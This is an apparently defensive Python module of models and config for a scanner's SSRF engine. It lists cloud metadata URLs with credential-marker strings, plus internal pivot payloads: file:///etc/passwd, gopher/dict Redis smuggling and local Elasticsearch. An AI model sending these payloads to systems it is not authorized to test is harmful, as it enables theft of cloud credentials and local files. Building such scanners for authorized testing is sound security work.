"""Models, cloud-metadata providers and config for the SSRF→metadata engine.

SSRF that reaches a cloud metadata endpoint (``169.254.169.254`` and friends) is one
of the highest-impact bugs: it hands an attacker the instance's IAM credentials. The
primary oracle is CONTENT — the metadata/credential markers reflected in the
response prove the server fetched the metadata service. An OAST callback is the
blind fallback (server reaches our collector with no reflection).

Read-only: the engine only substitutes a URL-typed parameter's value and GETs; the
*target* host stays in the allowlist (it is the target that makes the inner request).
"""

from __future__ import annotations

from dataclasses import dataclass
from datetime import datetime, timezone

from pydantic import BaseModel, Field

from ..models import Finding


@dataclass(frozen=True)
class MetadataProvider:
    """One cloud metadata service: where to point the SSRF and how to recognise a hit."""

    id: str
    name: str
    urls: tuple[str, ...]                 # metadata URLs to try as the SSRF target
    headers: tuple[tuple[str, str], ...]  # extra headers some providers require
    cred_markers: tuple[str, ...]         # presence ⇒ CREDENTIAL theft (critical)
    info_markers: tuple[str, ...]         # presence ⇒ metadata reached (high)


METADATA_PROVIDERS: list[MetadataProvider] = [
    MetadataProvider(
        "aws", "AWS IMDS",
        ("http://169.254.169.254/latest/meta-data/iam/security-credentials/",
         "http://169.254.169.254/latest/meta-data/"),
        (),
        ("AccessKeyId", "SecretAccessKey", "\"Token\"", "Expiration"),
        ("ami-id", "instance-id", "security-credentials", "instance-action"),
    ),
    MetadataProvider(
        "gcp", "GCP metadata",
        ("http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
         "http://metadata.google.internal/computeMetadata/v1/"),
        (("Metadata-Flavor", "Google"),),
        ("access_token", "\"expires_in\""),
        ("computeMetadata", "service-accounts", "numeric-project-id"),
    ),
    MetadataProvider(
        "azure", "Azure IMDS",
        ("http://169.254.169.254/metadata/instance?api-version=2021-02-01",),
        (("Metadata", "true"),),
        ("\"clientId\"", "access_token"),
        ("\"compute\"", "azEnvironment", "vmId", "\"subscriptionId\""),
    ),
    MetadataProvider(
        "digitalocean", "DigitalOcean metadata",
        ("http://169.254.169.254/metadata/v1.json",),
        (),
        (),
        ("droplet_id", "\"region\"", "interfaces"),
    ),
    MetadataProvider(
        "alibaba", "Alibaba Cloud metadata",
        ("http://100.100.100.200/latest/meta-data/",),
        (),
        (),
        ("instance-id", "ram/security-credentials"),
    ),
]

@dataclass(frozen=True)
class InternalTarget:
    """An SSRF pivot beyond cloud metadata: an internal host/port or a non-HTTP
    scheme (file://, gopher://, dict://), recognised by a DECISIVE marker the inner
    service reflects — never a generic 200 body (that would false-positive)."""

    id: str
    name: str
    urls: tuple[str, ...]      # SSRF payloads to try as the fetched value
    markers: tuple[str, ...]   # substrings that prove the inner target actually answered
    critical: bool             # local-file / datastore read ⇒ critical


#: Internal-pivot payloads. Each marker is chosen to be near-impossible on a normal
#: web response: ``:0:0:`` is the root line of /etc/passwd; ``redis_version`` only
#: appears in a Redis INFO reply reached via gopher/dict SSRF smuggling.
INTERNAL_TARGETS: list[InternalTarget] = [
    InternalTarget(
        "file_passwd", "local file read (/etc/passwd)",
        ("file:///etc/passwd", "file:/etc/passwd"),
        ("root:x:0:0:", "root:.:0:0:", ":0:0:root"),
        True,
    ),
    InternalTarget(
        "redis_smuggle", "internal Redis (gopher/dict smuggling)",
        ("dict://127.0.0.1:6379/INFO",
         "gopher://127.0.0.1:6379/_INFO%0d%0a",
         "dict://localhost:6379/INFO"),
        ("redis_version", "# Server\r\nredis", "used_memory"),
        True,
    ),
    InternalTarget(
        "internal_es", "internal Elasticsearch",
        ("http://127.0.0.1:9200/", "http://localhost:9200/"),
        ("\"cluster_name\"", "\"lucene_version\"", "You Know, for Search"),
        True,
    ),
]

#: Parameter names that commonly carry a server-fetched URL (SSRF candidates).
URL_PARAM_HINTS: tuple[str, ...] = (
    "url", "uri", "u", "link", "src", "source", "dest", "destination", "target",
    "redirect", "redirect_uri", "redirect_url", "next", "continue", "return",
    "callback", "webhook", "image", "img", "imageurl", "photo", "avatar", "file",
    "path", "fetch", "load", "proxy", "remote", "host", "domain", "site", "feed",
    "open", "data", "endpoint", "api", "request", "to", "out", "view", "show",
)


class SsrfConfig(BaseModel):
    """Bounds for an SSRF→metadata scan."""

    max_candidates: int = Field(default=60, ge=1)
    max_requests: int = Field(default=200, ge=1)
    request_timeout: float = Field(default=10.0, gt=0)
    total_timeout: int = Field(default=180, ge=1)
    max_body_bytes: int = Field(default=100_000, ge=1)
    use_oast: bool = Field(default=False, description="Also try a blind OAST payload.")
    probe_internal: bool = Field(
        default=True,
        description="Also pivot to internal targets beyond cloud metadata "
                    "(file:// disclosure, gopher/dict Redis, internal ES) — "
                    "each confirmed by a decisive service-specific marker.",
    )


class SsrfMetadataResult(BaseModel):
    """Output of an SSRF→metadata scan."""

    job_id: str
    target: str
    role: str = "anonymous"
    created_at: datetime = Field(default_factory=lambda: datetime.now(timezone.utc))
    findings: list[Finding] = Field(default_factory=list)
    stats: dict = Field(default_factory=dict)
